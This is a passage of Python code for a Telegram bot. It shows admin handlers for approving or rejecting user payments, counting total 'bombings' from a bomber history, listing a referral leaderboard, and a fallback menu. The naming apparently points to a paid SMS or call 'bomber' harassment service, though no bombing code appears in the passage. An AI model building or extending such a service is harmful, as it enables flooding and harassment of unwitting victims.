            pass
        try:
            bot.edit_message_caption("✅ Approved", call.message.chat.id, call.message.message_id)
        except:
            pass
    else:
        req["status"] = "rejected"
        save_db("payment_requests", payment_requests)
        try:
            bot.send_message(int(req["user_id"]), "❌ Payment rejected. Contact support.")
        except:
            pass
        try:
            bot.edit_message_caption("❌ Rejected", call.message.chat.id, call.message.message_id)
        except:
            pass

@bot.message_handler(func=lambda m: m.text == "💣 Bombings" and is_admin(m.from_user.id))
def admin_bombings(msg):
    total = sum(len(v) for v in bomber_history.values())
    bot.send_message(msg.chat.id, f"💣 <b>Total Bombings:</b> {total}")

@bot.message_handler(func=lambda m: m.text == "🏆 Referral Leaderboard" and is_admin(m.from_user.id))
def admin_leaderboard(msg):
    top = sorted(referrals.items(), key=lambda x: x[1], reverse=True)[:10]
    txt = "🏆 <b>Referral Leaderboard</b>\n━━━━━━━━━━━━━━━━━\n"
    for i, (uid, cnt) in enumerate(top, 1):
        name = users.get(uid, {}).get("first_name", "Unknown")
        txt += f"{i}. {name} (<code>{uid}</code>) — {cnt} refs\n"
    bot.send_message(msg.chat.id, txt if top else "No data")

@bot.message_handler(func=lambda m: m.text == "🔙 Main Menu" and is_admin(m.from_user.id))
def admin_back(msg):
    bot.send_message(msg.chat.id, "🔙 Main menu", reply_markup=main_menu(msg.from_user.id))

# ═══════════════════════════════════════════════════════════════
#   FALLBACK
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: True)
def fallback(msg):
    bot.send_message(msg.chat.id, "❓ Use the menu or /start",
                     reply_markup=main_menu(msg.from_user.id))

# ═══════════════════════════════════════════════════════════════
print("🚀 Starting bot...")
bot.infinity_polling(timeout=60, long_polling_timeout=60)
